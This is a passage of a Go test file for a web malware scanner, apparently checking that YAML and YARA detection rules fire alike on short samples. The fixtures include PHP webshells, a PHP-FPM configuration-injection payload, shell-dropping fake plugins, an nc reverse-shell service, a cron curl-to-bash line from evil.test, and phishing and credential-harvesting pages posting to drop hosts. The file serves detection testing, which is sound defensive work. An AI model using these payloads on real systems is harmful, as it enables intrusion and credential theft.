payload = "auto_prepend_file%0d%0aPHP_VALUE%0d%0aallow_url_include%3DOn"
send(target, path_info=PATH_INFO, body=payload)
`,
		},
		{
			name: "encoded FastCGI setting without path underflow markers",
			rule: "exploit_php_fpm_rce",
			ext:  ".py",
			sample: `setting = "%0d%0aPHP_VALUE%0d%0amemory_limit%3D256M"
send_configuration(setting)
`,
		},
		{
			name: "PHP-FPM underflow with PATH_INFO and a different PHP_VALUE",
			rule: "exploit_php_fpm_rce",
			ext:  ".go",
			want: true,
			sample: `payload := "PATH_INFO=/index.php/PHP%0d%0aPHP_VALUE%0d%0asession.auto_start%3D1"
send(target, payload)
`,
		},
		{
			name: "firewall installed through auto_prepend_file",
			rule: "exploit_php_fpm_rce",
			sample: `<?php
// Installed by editing .user.ini or the pool PHP_VALUE directive.
$request_path = isset($_SERVER['PATH_INFO']) ? $_SERVER['PATH_INFO'] : '';
if (ini_get('auto_prepend_file') === '') {
    $this->warn_firewall_not_loaded();
}
`,
		},
		{
			name: "fake plugin decoding a shell on activation",
			rule: "exploit_wp_fake_plugin_installer",
			want: true,
			sample: `<?php
/* Plugin Name: SEO Booster */
register_activation_hook(__FILE__, 'seob_activate');
function seob_activate() {
    file_put_contents(ABSPATH . 'wp-includes/rest-api.php', base64_decode($GLOBALS['seob_stage']));
}
`,
		},
		{
			name: "plugin creating its cache directory guard on activation",
			rule: "exploit_wp_fake_plugin_installer",
			sample: `<?php
/* Plugin Name: Cache Warmer */
register_activation_hook(__FILE__, 'cw_install');
function cw_install() {
    wp_mkdir_p(plugin_dir_path(__FILE__) . 'cache');
    file_put_contents(plugin_dir_path(__FILE__) . 'cache/index.php', "<?php // Silence is golden.");
}
`,
		},
		{
			name: "fake plugin inflating a PHP payload on activation",
			rule: "exploit_wp_fake_plugin_installer",
			want: true,
			sample: `<?php
register_activation_hook(__FILE__, 'activate_payload');
file_put_contents(ABSPATH . 'wp-includes/cache.php', gzinflate($packed));
`,
		},
		{
			name: "PHPMailer relay taking its recipient from the request",
			rule: "mailer_phpmailer_abuse",
			want: true,
			sample: `<?php
require_once 'vendor/phpmailer/PHPMailer.php';
$mailer = new PHPMailer(true);
$mailer->addAddress($_POST['rcpt']);
$mailer->Subject = $_POST['subject'];
$mailer->Body = $_POST['body'];
if (!$mailer->send()) {
    mail($_POST['rcpt'], $_POST['subject'], $_POST['body']);
}
`,
		},
		{
			name: "contact form passing only the sender name from the request",
			rule: "mailer_phpmailer_abuse",
			sample: `<?php
require_once 'vendor/phpmailer/PHPMailer.php';
$mailer = new PHPMailer();
$mailer->addAddress(get_option('admin_email'), sanitize_text_field($_POST['name']));
$mailer->Body = wp_kses_post($_POST['message']);
$mailer->send();
mail(get_option('admin_email'), 'Contact form copy', $body);
`,
		},
		{
			name: "JavaScript documentation for an unsafe PHPMailer relay",
			rule: "mailer_phpmailer_abuse",
			ext:  ".js",
			sample: `// Unsafe PHPMailer example:
// $mailer->addAddress($_POST['rcpt']);
// mail($_POST['rcpt'], $_POST['subject'], $_POST['body']);
`,
		},
		{
			name: "XML documentation embedding an unsafe PHPMailer example",
			rule: "mailer_phpmailer_abuse",
			ext:  ".xml",
			sample: `<?xml version="1.0"?>
<example><![CDATA[
PHPMailer
$mailer->addAddress($_POST['rcpt']);
mail($_POST['rcpt'], $_POST['subject'], $_POST['body']);
]]></example>
`,
		},
		{
			name: "PHPMailer relay taking a BCC recipient from the request",
			rule: "mailer_phpmailer_abuse",
			want: true,
			sample: `<?
$mailer = new PHPMailer();
$mailer->addBCC($_REQUEST['bcc']);
mail($fallback, $subject, $body);
`,
		},
		{
			name: "Weevely stager building and calling its agent",
			rule: "revshell_weevely_agent",
			want: true,
			sample: `<?php
$k="w3ev3ly";
$o=create_function('$a','eval(base64_decode($a));');
$p=$o('',$k);$p();
`,
		},
		{
			name: "create_function shim for PHP 5 compatibility",
			rule: "revshell_weevely_agent",
			sample: `<?php
if (!function_exists('create_function')) {
    function create_function($args, $code) {
        return eval('return function(' . $args . ') { ' . $code . '; };');
    }
}
$double = create_function('$x', 'return $x * 2;');
echo $double(21);
`,
		},
		{
			name: "error log quoting a failed plugin file write",
			rule: "dropper_wp_plugin_installer",
			ext:  ".log",
			sample: `[21-Aug-2023 16:37:55 UTC] PHP Warning:  file_put_contents(/home/example/public_html/wp-content/plugins/wp-cache/config.php): Failed to open stream: Permission denied in /home/example/public_html/wp-content/plugins/wp-cache/loader.php on line 88
[21-Aug-2023 16:37:56 UTC] PHP Notice:  Undefined index: mode in /home/example/public_html/wp-content/plugins/wp-cache/loader.php on line 91
`,
		},
		{
			name: "PHP-named error log quoting a failed plugin file write",
			rule: "dropper_wp_plugin_installer",
			ext:  ".php",
			sample: `[21-Aug-2023 16:37:55 UTC] PHP Warning:  file_put_contents(/home/example/public_html/wp-content/plugins/wp-cache/config.php): Failed to open stream: Permission denied in /home/example/public_html/wp-content/plugins/wp-cache/loader.php on line 88
[21-Aug-2023 16:37:56 UTC] PHP Notice:  Undefined index: mode in /home/example/public_html/wp-content/plugins/wp-cache/loader.php on line 91
`,
		},
		{
			name: "XML document quoting a failed plugin file write",
			rule: "dropper_wp_plugin_installer",
			ext:  ".php",
			sample: `<?xml version="1.0"?>
<error>file_put_contents(/home/example/public_html/wp-content/plugins/wp-cache/config.php): Failed to open stream</error>
`,
		},
		{
			name: "XML stylesheet instruction quoting a failed plugin file write",
			rule: "dropper_wp_plugin_installer",
			ext:  ".php",
			sample: `<?xml-stylesheet type="text/xsl" href="errors.xsl"?>
<error>file_put_contents(/home/example/public_html/wp-content/plugins/wp-cache/config.php): Failed to open stream</error>
`,
		},
		{
			name: "compiled template named after slots",
			rule: "spam_casino_doorway",
			sample: `<?php
echo "<div style=\"display:none\">";
$this->loadTemplate("slots.twig", "settings/slots.twig", 23)->display($context);`,
		},
		{
			name: "product page with a poker motif",
			rule: "spam_casino_doorway",
			ext:  ".html",
			sample: `<div class="cart-popup" style="display:none"></div>
<h1>Cutlery set with poker motif</h1><p>Free delivery. Add to wishlist and win a voucher.</p>`,
		},
		{
			name:   "hidden casino links",
			rule:   "spam_casino_doorway",
			ext:    ".html",
			want:   true,
			sample: `<div style="display:none"><a href="https://casino.example/">best online casino</a></div>`,
		},
		{
			name: "SOCKS5 client over a stream wrapper",
			rule: "network_socks_proxy",
			sample: `<?php
/**
 * SOCKS5 proxy connection class
 */
class Client_SOCKS5 extends SocketWrapper {
    protected function connect($host, $port) {
        $this->write(pack('C5', 0x05, 0x01, 0x00, 0x03, strlen($host)) . $host . pack('n', $port));
    }
}`,
		},
		{
			name: "raw-socket SOCKS relay",
			rule: "network_socks_proxy",
			want: true,
			sample: `<?php
$srv = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
socket_write($c, chr(0x05) . chr(0x00)); // SOCKS reply
$up = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
socket_connect($up, $host, $port);`,
		},
		{
			name:     "test fixture downloaded from a gist",
			rule:     "php_dropper_gist",
			yaraRule: "php_dropper_github_gist",
			sample: `<?php
$request = new Request('https://gist.githubusercontent.com/example/abc/raw/fixture.json');
$this->assertEquals(200, $this->client->send($request)->getStatusCode());`,
		},
		{
			name:     "ionCube extension check with no decoder",
			rule:     "obfuscation_ionCube_fake",
			yaraRule: "obfuscation_fake_ioncube",
			sample: `<?php
if (extension_loaded('ionCube Loader') && ioncube_loader_iversion() < 40009) {
    $warnings['ioncube'] = ioncube_loader_version();
}
$text = "Your ionCube Loader extension is incompatible with Phar files.";`,
		},
		{
			name:     "fake ionCube loader naming the encoder first",
			rule:     "obfuscation_ionCube_fake",
			yaraRule: "obfuscation_fake_ioncube",
			want:     true,
			sample: `<?php
/* This file is protected by ionCube Encoder */
eval(gzinflate(base64_decode('S03OyFdIzs8rSc0rUVTyyM/LU0hKLM4pzs9RBAA=')));`,
		},
		{
			name:     "fake ionCube loader naming the encoder last",
			rule:     "obfuscation_ionCube_fake",
			yaraRule: "obfuscation_fake_ioncube",
			want:     true,
			sample: `<?php
assert(base64_decode('ZWNobyAiaGVsbG8iOw==')); // ionCube encoded`,
		},
		{
			name:   "request body assigned then run as a command",
			rule:   "dropper_php_input_stream",
			want:   true,
			sample: "<?php\n$body = file_get_contents('php://input');\nsystem($body);\n",
		},
		{
			name:   "request body passed straight to a command",
			rule:   "dropper_php_input_stream",
			want:   true,
			sample: `<?php passthru(base64_decode(file_get_contents("php://input")));`,
		},
		{
			name: "upper case request body command",
			rule: "dropper_php_input_stream",
			want: true,
			sample: `<?php $C = @FILE_GET_CONTENTS('PHP://INPUT'); // run
SHELL_EXEC($C);`,
		},
		{
			name: "request body read for JSON with an unrelated command",
			rule: "dropper_php_input_stream",
			sample: `<?php
class Api_Entry {
    public function read() {
        $raw = file_get_contents('php://input');
        return json_decode($raw, true);
    }
}
function api_diagnostics() {
    $handle = popen('uname -a', 'r');
    $out = fread($handle, 256);
    pclose($handle);
    return $out;
}`,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			// Each case only reads the two scanners: the YAML scanner guards
			// its rules with an RWMutex, and yara-x builds a throwaway scanner
			// per Scan call over immutable compiled rules. Scanning hundreds of
			// small samples one at a time is what made this the slowest test in
			// the suite.
			t.Parallel()

			ext := tc.ext
			if ext == "" {
				ext = ".php"
			}
			yaraRule := tc.yaraRule
			if yaraRule == "" {
				yaraRule = tc.rule
			}
			yamlMatches := yamlScanner.ScanContent([]byte(tc.sample), ext)
			yamlHit := hasSignatureRule(yamlMatches, tc.rule)
			yaraMatches := yaraScanner.ScanBytes([]byte(tc.sample))
			yaraHit := hasRepositoryYaraRule(yaraMatches, yaraRule)
			if yamlHit != yaraHit {
				t.Fatalf("%s/%s outcome differs: YAML=%t YARA=%t", tc.rule, yaraRule, yamlHit, yaraHit)
			}
			if yamlHit != tc.want {
				t.Errorf("%s outcome = %t, want %t", tc.rule, yamlHit, tc.want)
			}
			if tc.wantCategory != "" {
				if category, ok := signatureRuleCategory(yamlMatches, tc.rule); !ok || category != tc.wantCategory {
					t.Errorf("%s category = %q, want %q", tc.rule, category, tc.wantCategory)
				}
				if category, ok := repositoryYaraRuleCategory(yaraMatches, yaraRule); !ok || category != tc.wantCategory {
					t.Errorf("%s category = %q, want %q", yaraRule, category, tc.wantCategory)
				}
			}
			if tc.absentYaraRule != "" && hasRepositoryYaraRule(yaraMatches, tc.absentYaraRule) {
				t.Errorf("%s unexpectedly also matched %s", tc.rule, tc.absentYaraRule)
			}
		})
	}
}

func TestRenamedYARARuleClaims(t *testing.T) {
	_, thisFile, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller failed")
	}
	configsDir := filepath.Join(filepath.Dir(thisFile), "..", "..", "configs")

	yaraScanner, err := csmyara.NewScanner(configsDir)
	if err != nil {
		t.Fatalf("loading YARA rules: %v", err)
	}
	yamlScanner := signatures.NewScanner(configsDir)
	if err := yamlScanner.LoadError(); err != nil {
		t.Fatalf("loading YAML rules: %v", err)
	}

	tests := []struct {
		name        string
		yamlRule    string
		yaraRule    string
		ext         string
		sample      string
		wantYAMLHit bool
		wantYARAHit bool
	}{
		{
			name:        "fake ionCube loader rename",
			yamlRule:    "obfuscation_ionCube_fake",
			yaraRule:    "obfuscation_fake_ioncube",
			ext:         ".php",
			sample:      "<?php\n/* ionCube Loader */\neval(str_rot13(base64_decode($p)));",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "stream wrapper rename",
			yamlRule:    "dropper_php_stream_wrapper",
			yaraRule:    "dropper_stream_wrapper_abuse",
			ext:         ".php",
			sample:      `<?php require('zip://payload.zip#shell.php');`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "dynamic callback body with nonempty parameters",
			yamlRule:    "obfuscation_create_function",
			yaraRule:    "obfuscation_create_function_exec",
			ext:         ".php",
			sample:      `<?php $f = create_function('$a', $_COOKIE['code']); $f(1);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "dynamic callback compressed body",
			yamlRule:    "obfuscation_create_function",
			yaraRule:    "obfuscation_create_function_exec",
			ext:         ".php",
			sample:      `<?php $f = create_function('$a', gzuncompress($payload)); $f(1);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "dynamic callback wrapper with request validation",
			yamlRule: "obfuscation_create_function",
			yaraRule: "obfuscation_create_function_exec",
			ext:      ".php",
			sample:   `<?php function create_function($args, $code) { if (isset($_SERVER['REQUEST_METHOD'])) { validate($code); } return \create_function($args, $code); }`,
		},
		{
			name:        "stream wrapper filter arm",
			yamlRule:    "dropper_php_stream_wrapper",
			yaraRule:    "dropper_stream_wrapper_abuse",
			ext:         ".php",
			sample:      `<?php include('php://filter/convert.base64-decode/resource=payload');`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "stream wrapper expect arm",
			yamlRule:    "dropper_php_stream_wrapper",
			yaraRule:    "dropper_stream_wrapper_abuse",
			ext:         ".php",
			sample:      `<?php require('expect://id');`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "stream wrapper zip include without parentheses",
			yamlRule:    "dropper_php_stream_wrapper",
			yaraRule:    "dropper_stream_wrapper_abuse",
			ext:         ".php",
			sample:      `<?php include 'zip://' . __DIR__ . '/cache.bin#main.php';`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "stream wrapper zip require_once",
			yamlRule:    "dropper_php_stream_wrapper",
			yaraRule:    "dropper_stream_wrapper_abuse",
			ext:         ".php",
			sample:      `<?php Require_Once("zip://cache.bin#main.php");`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "htaccess handler rename",
			yamlRule:    "exploit_htaccess_handler",
			yaraRule:    "exploit_htaccess_handler_abuse",
			ext:         ".htaccess",
			sample:      "AddHandler application/x-httpd-php .jpg\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "systemd service rename",
			yamlRule:    "backdoor_systemd_service",
			yaraRule:    "backdoor_systemd_service_malicious",
			ext:         ".service",
			sample:      "[Service]\nExecStart=/bin/nc -e /bin/sh 203.0.113.5 4444\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "CryptoLoot rename",
			yamlRule:    "miner_cryptoloot_js",
			yaraRule:    "miner_cryptoloot",
			ext:         ".js",
			sample:      `const minerURL = 'https://crypto-loot.com/lib/miner.js';`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "CryptoLoot brand rename",
			yamlRule:    "miner_cryptoloot_js",
			yaraRule:    "miner_cryptoloot",
			ext:         ".js",
			sample:      `const miner = new cryptoloot.Anonymous('site-key');`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "miner shell rename",
			yamlRule:    "miner_shell_script",
			yaraRule:    "miner_shell_downloader",
			ext:         ".sh",
			sample:      "#!/bin/sh\ncurl${IFS}https://evil.test/xmrig\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "eval decoder rename",
			yamlRule:    "php_eval_decode_chain",
			yaraRule:    "php_eval_base64_chain",
			ext:         ".php",
			sample:      `<?php eval(gzuncompress(base64_decode($payload)));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "brute force credential loop",
			yamlRule: "network_brute_force",
			yaraRule: "network_brute_force_tool",
			ext:      ".php",
			sample: `<?php
foreach ($passwords as $pass) {
    $socket = fsockopen($host, 22);
}`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "brute force list consumer",
			yamlRule: "network_brute_force",
			yaraRule: "network_brute_force_tool",
			ext:      ".php",
			sample: `<?php
while ($passwords) {
    $pass = array_shift($passwords);
    $socket = fsockopen($host, 22);
}`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "brute force hardening",
			yamlRule: "network_brute_force",
			yaraRule: "network_brute_force_tool",
			ext:      ".php",
			sample: `<?php
$passwords = get_option('stored_passwords');
function ping_host($host) { return fsockopen($host, 443); }`,
			wantYAMLHit: true,
			wantYARAHit: false,
		},
		{
			name:     "inline-hidden footer link",
			yamlRule: "spam_link_injector",
			yaraRule: "spam_wp_footer_injection",
			ext:      ".php",
			sample: `<?php add_action('wp_footer', function () {
    echo '<a href="https://spam.example/" style="display:none">cheap pills</a>';
});`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "footer injection hardening",
			yamlRule: "spam_link_injector",
			yaraRule: "spam_wp_footer_injection",
			ext:      ".php",
			sample: `<?php add_action('wp_footer', function () {
    echo '<style>.notice{display:none}</style><a href="https://docs.example/">Help</a>';
});`,
			wantYAMLHit: true,
			wantYARAHit: false,
		},
		{
			name:     "request-fed fake plugin eval",
			yamlRule: "wp_fake_plugin_eval",
			yaraRule: "webshell_wp_fake_plugin",
			ext:      ".php",
			sample: `<?php
/* Plugin Name: Cache Helper */
eval(base64_decode($_POST['payload']));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "encoded fake plugin eval",
			yamlRule: "wp_fake_plugin_eval",
			yaraRule: "webshell_wp_fake_plugin",
			ext:      ".php",
			sample: `<?php
/* Plugin Name: Cache Helper */
eval(base64_decode('PD9waHAgZXZhbCgkX1BPU1RbJ2MnXSk7ID8+AAAA'));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "fake plugin eval hardening",
			yamlRule: "wp_fake_plugin_eval",
			yaraRule: "webshell_wp_fake_plugin",
			ext:      ".php",
			sample: `<?php
/* Plugin Name: Backup Helper */
function run_backup() {
    $command = '/usr/bin/mysqldump --version';
    exec($command);
}`,
			wantYAMLHit: true,
			wantYARAHit: false,
		},
		{
			name:     "unauthenticated fake plugin upload",
			yamlRule: "wp_fake_plugin_upload",
			yaraRule: "dropper_uploader_no_auth",
			ext:      ".php",
			sample: `<?php
/* Plugin Name: Media Helper */
move_uploaded_file($_FILES['payload']['tmp_name'], '/uploads/shell.php');`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "fake plugin upload hardening",
			yamlRule: "wp_fake_plugin_upload",
			yaraRule: "dropper_uploader_no_auth",
			ext:      ".php",
			sample: `<?php
/* Plugin Name: Media Helper */
session_start();
move_uploaded_file($_FILES['image']['tmp_name'], '/uploads/image.jpg');`,
			wantYAMLHit: true,
			wantYARAHit: false,
		},
		{
			name:        "cron reverse shell rename",
			yamlRule:    "backdoor_cron_reverse_shell",
			yaraRule:    "backdoor_cron_downloader",
			ext:         ".sh",
			sample:      "*/5 * * * * curl -s http://evil.test/p.sh | bash\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "must-use plugin loader rename",
			yamlRule:    "backdoor_wp_muplugin_loader",
			yaraRule:    "backdoor_wp_muplugin",
			ext:         ".php",
			sample:      `<?php @include(ABSPATH . 'wp-content/mu-plugins/' . base64_decode('c2hlbGwucGhw'));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "bash CGI webshell rename",
			yamlRule: "cgi_bash_webshell",
			yaraRule: "cgi_webshell_bash",
			ext:      ".cgi",
			sample: "#!/bin/bash\n" +
				"echo \"Content-type: text/html\"\n" +
				"echo \"\"\n" +
				"eval \"$(echo $QUERY_STRING | base64 -d)\"\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "xmlrpc multicall rename",
			yamlRule: "exploit_wp_xmlrpc",
			yaraRule: "exploit_wp_xmlrpc_abuse",
			ext:      ".php",
			sample: `<?php
$body = '<methodName>system.multicall</methodName>';
$r = wp_remote_post('https://target.test/xmlrpc.php', array('body' => $body));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "gsocket persistence rename",
			yamlRule:    "gsocket_persistence",
			yaraRule:    "gsocket_cron_persistence",
			ext:         ".sh",
			sample:      "# SEED PRNG\nexec -a defunct-kernel /usr/bin/gs-netcat -k /tmp/.k -il\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "CoinHive rename",
			yamlRule:    "miner_coinhive_js",
			yaraRule:    "miner_coinhive",
			ext:         ".js",
			sample:      "var miner = new CoinHive.Anonymous('sitekey');\nminer.start();\n",
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "assert decoder rename",
			yamlRule:    "obfuscation_assert_string",
			yaraRule:    "obfuscation_assert_exec",
			ext:         ".php",
			sample:      `<?php assert(base64_decode($_POST['x']));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "gist dropper rename",
			yamlRule:    "php_dropper_gist",
			yaraRule:    "php_dropper_github_gist",
			ext:         ".php",
			sample:      `<?php eval(file_get_contents('https://gist.githubusercontent.com/a/b/raw/p.txt'));`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "open_basedir reset rename",
			yamlRule:    "php_open_basedir_override",
			yaraRule:    "exploit_open_basedir_escape",
			ext:         ".php",
			sample:      `<?php ini_set("open_basedir", "/");`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "LiteSpeed disguise rename",
			yamlRule: "webshell_litespeed_backdoor",
			yaraRule: "webshell_litespeed_disguise",
			ext:      ".php",
			sample: `<?php
/* litespeed cache helper */
eval($_POST['c']);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "hidden container link farm",
			yamlRule: "spam_hidden_div_links",
			yaraRule: "spam_hidden_links",
			ext:      ".html",
			sample: `<div style="display:none">
<a href="https://cheap-pills.example.test/1">buy</a>
<a href="https://cheap-pills.example.test/2">buy</a>
<a href="https://cheap-pills.example.test/3">buy</a>
<a href="https://cheap-pills.example.test/4">buy</a>
<a href="https://cheap-pills.example.test/5">buy</a>
<a href="https://cheap-pills.example.test/6">buy</a>
<a href="https://cheap-pills.example.test/7">buy</a>
<a href="https://cheap-pills.example.test/8">buy</a>
</div>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "hidden container link farm with nested labels",
			yamlRule: "spam_hidden_div_links",
			yaraRule: "spam_hidden_links",
			ext:      ".html",
			sample: `<div style="display:none">
<a href="https://cheap-pills.example.test/1"><span>buy</span></a>
<a href="https://cheap-pills.example.test/2"><span>buy</span></a>
<a href="https://cheap-pills.example.test/3"><span>buy</span></a>
<a href="https://cheap-pills.example.test/4"><span>buy</span></a>
<a href="https://cheap-pills.example.test/5"><span>buy</span></a>
<a href="https://cheap-pills.example.test/6"><span>buy</span></a>
<a href="https://cheap-pills.example.test/7"><span>buy</span></a>
<a href="https://cheap-pills.example.test/8"><span>buy</span></a>
</div>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "hidden container below the shared link threshold",
			yamlRule: "spam_hidden_div_links",
			yaraRule: "spam_hidden_links",
			ext:      ".html",
			sample: `<div style="display:none">
<a href="https://cheap-pills.example.test/1">buy</a>
<a href="https://cheap-pills.example.test/2">buy</a>
<a href="https://cheap-pills.example.test/3">buy</a>
<a href="https://cheap-pills.example.test/4">buy</a>
<a href="https://cheap-pills.example.test/5">buy</a>
<a href="https://cheap-pills.example.test/6">buy</a>
<a href="https://cheap-pills.example.test/7">buy</a>
</div>`,
			wantYAMLHit: false,
			wantYARAHit: false,
		},
		{
			name:     "hidden link farm with unquoted image links",
			yamlRule: "spam_hidden_div_links",
			yaraRule: "spam_hidden_links",
			ext:      ".html",
			sample: `<div style="display:none">` + strings.Repeat(
				`<a class="spam" href=https://cheap-pills.example.test/><img alt="buy" src="pill.png"></a>`, 8) + `</div>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			// A link farm is a link farm whatever element hides it; pinning the
			// rules to div would write a blind spot into the test.
			name:     "hidden non-div link collection",
			yamlRule: "spam_hidden_div_links",
			yaraRule: "spam_hidden_links",
			ext:      ".html",
			sample: `<section style="display:none">` + strings.Repeat(
				`<a href="https://cheap-pills.example.test/">buy</a>`, 8) + `</section>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "OneDrive kit posting off-site with script",
			yamlRule: "phishing_onedrive",
			yaraRule: "phishing_sharepoint",
			ext:      ".html",
			sample: `<html><head><title>OneDrive - Microsoft</title></head><body>
<form id="f"><input type="password" name="p"></form>
<script>fetch('https://drop.example.test/od.php', {method: 'POST', body: new FormData(document.getElementById('f'))});</script>
</body></html>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "login form posting to a Workers address",
			yamlRule: "phishing_workers_dev_exfil",
			yaraRule: "phishing_credential_exfil",
			ext:      ".html",
			sample: `<form action="https://drop.example.workers.dev/c" method="post">
<input type="text" name="u"><input type="password" name="p"></form>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "harvester mailing a hardcoded drop box",
			yamlRule: "credential_mailer",
			yaraRule: "credential_harvester_php",
			ext:      ".php",
			sample: `<?php
$e = $_POST['email'];
$p = $_POST['password'];
mail('drop@collector.example.test', 'result', "$e|$p");`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "plugin signing in to its vendor cloud account",
			yamlRule: "credential_mailer",
			yaraRule: "credential_harvester_php",
			ext:      ".php",
			// Both credential fields are posted and the only "mail(" in the
			// file is the tail of an identifier. Neither engine may fire.
			sample: `<?php
public function get_user_email() { return sanitize_email( $this->user_email ); }
public function connect() {
	$email    = isset( $_POST['email'] ) ? sanitize_email( wp_unslash( $_POST['email'] ) ) : '';
	$password = isset( $_POST['password'] ) ? $_POST['password'] : '';
	return wp_remote_post( $this->api . '/login', array( 'email' => $email, 'password' => $password ) );
}`,
			wantYAMLHit: false,
			wantYARAHit: false,
		},
		{
			name:        "hidden pharmacy doorway",
			yamlRule:    "spam_pharma_generic",
			yaraRule:    "spam_pharma",
			ext:         ".html",
			sample:      `<div style="display:none">Order now from our online pharmacy, no prescription needed.</div>`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "pharma signals spread across separate content",
			yamlRule:    "spam_pharma_generic",
			yaraRule:    "spam_pharma",
			ext:         ".html",
			sample:      "pharmacy" + strings.Repeat("x", 600) + "buy online" + strings.Repeat("x", 600) + "display:none",
			wantYAMLHit: false,
			wantYARAHit: false,
		},
		{
			name:        "pharma signals inside the scheduled shared window",
			yamlRule:    "spam_pharma_generic",
			yaraRule:    "spam_pharma",
			ext:         ".html",
			sample:      "pharmacy" + strings.Repeat("x", 500) + "buy online" + strings.Repeat("x", 100) + "display:none",
			wantYAMLHit: false,
			wantYARAHit: true,
		},
		{
			name:        "request evaluated through a local",
			yamlRule:    "webshell_generic_eval_request",
			yaraRule:    "webshell_generic_passthru",
			ext:         ".php",
			sample:      `<?php $x = $_REQUEST['a']; eval($x);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:     "fake theme shell",
			yamlRule: "webshell_wp_fake_theme",
			yaraRule: "webshell_wp_fake_plugin",
			ext:      ".php",
			sample: `<?php
/*
Theme Name: Twenty Sixteen Child
*/
$c = $_GET['c'];
system($c);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
		{
			name:        "core file modification rename",
			yamlRule:    "wp_core_file_modify",
			yaraRule:    "exploit_wp_core_modification",
			ext:         ".php",
			sample:      `<?php file_put_contents(ABSPATH . 'wp-includes/class-wp-hook.php', $payload);`,
			wantYAMLHit: true,
			wantYARAHit: true,
		},
	}

	proven := make(map[string]string)
	for _, tc := range tests {
		if tc.wantYAMLHit && tc.wantYARAHit {
			proven[tc.yamlRule] = tc.yaraRule
		}
		t.Run(tc.name, func(t *testing.T) {
			yamlHit := hasSignatureRule(yamlScanner.ScanContent([]byte(tc.sample), tc.ext), tc.yamlRule)
			yaraHit := hasRepositoryYaraRule(yaraScanner.ScanBytes([]byte(tc.sample)), tc.yaraRule)
			if yamlHit != tc.wantYAMLHit {
				t.Errorf("%s outcome = %t, want %t", tc.yamlRule, yamlHit, tc.wantYAMLHit)
			}
			if yaraHit != tc.wantYARAHit {
				t.Errorf("%s outcome = %t, want %t", tc.yaraRule, yaraHit, tc.wantYARAHit)
			}
		})
	}

	// An alias asserts that the scheduled-scan path still catches what the
	// realtime-only rule catches. Requiring a positive claim here is what turns
	// that assertion into evidence: shared literals are not shared behaviour,
	// and a covering rule can match a sample only because the sample carried an
	// unrelated signal. An alias added without a sample that fires both rules
	// fails this test.
	var unproven []string
	for yamlRule, yaraRule := range parseRenamedYARARules(t) {
		if proven[yamlRule] != yaraRule {
			unproven = append(unproven, yamlRule+" -> "+yaraRule)
		}
	}
	sort.Strings(unproven)
	if len(unproven) > 0 {
		t.Errorf("%d renamed rules have no claim sample firing both the YAML rule and its YARA counterpart: %v", len(unproven), unproven)
	}
}

// parseRenamedYARARules reads the alias map out of the signatures parity test.
// The map is test-only state in another package, so it cannot be imported;
// reading the declaration is what keeps the claims here from drifting away
// from the aliases they are supposed to prove.
func parseRenamedYARARules(t *testing.T) map[string]string {
	t.Helper()

	_, thisFile, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller failed")
	}
	path := filepath.Join(filepath.Dir(thisFile), "..", "signatures", "rule_parity_test.go")
	source, err := os.ReadFile(path) // #nosec G304 -- fixed sibling test source
	if err != nil {
		t.Fatalf("reading %s: %v", path, err)
	}
	block := regexp.MustCompile(`(?s)var renamedYARARules = map\[string\]string\{(.*?)\n\}`).FindSubmatch(source)
	if block == nil {
		t.Fatalf("renamedYARARules declaration not found in %s", path)
	}
	aliases := make(map[string]string)
	for _, match := range regexp.MustCompile(`"([A-Za-z0-9_]+)":\s*"([A-Za-z0-9_]+)"`).FindAllSubmatch(block[1], -1) {
		aliases[string(match[1])] = string(match[2])
	}
	if len(aliases) == 0 {
		t.Fatalf("no aliases parsed from %s", path)
	}
	return aliases
}

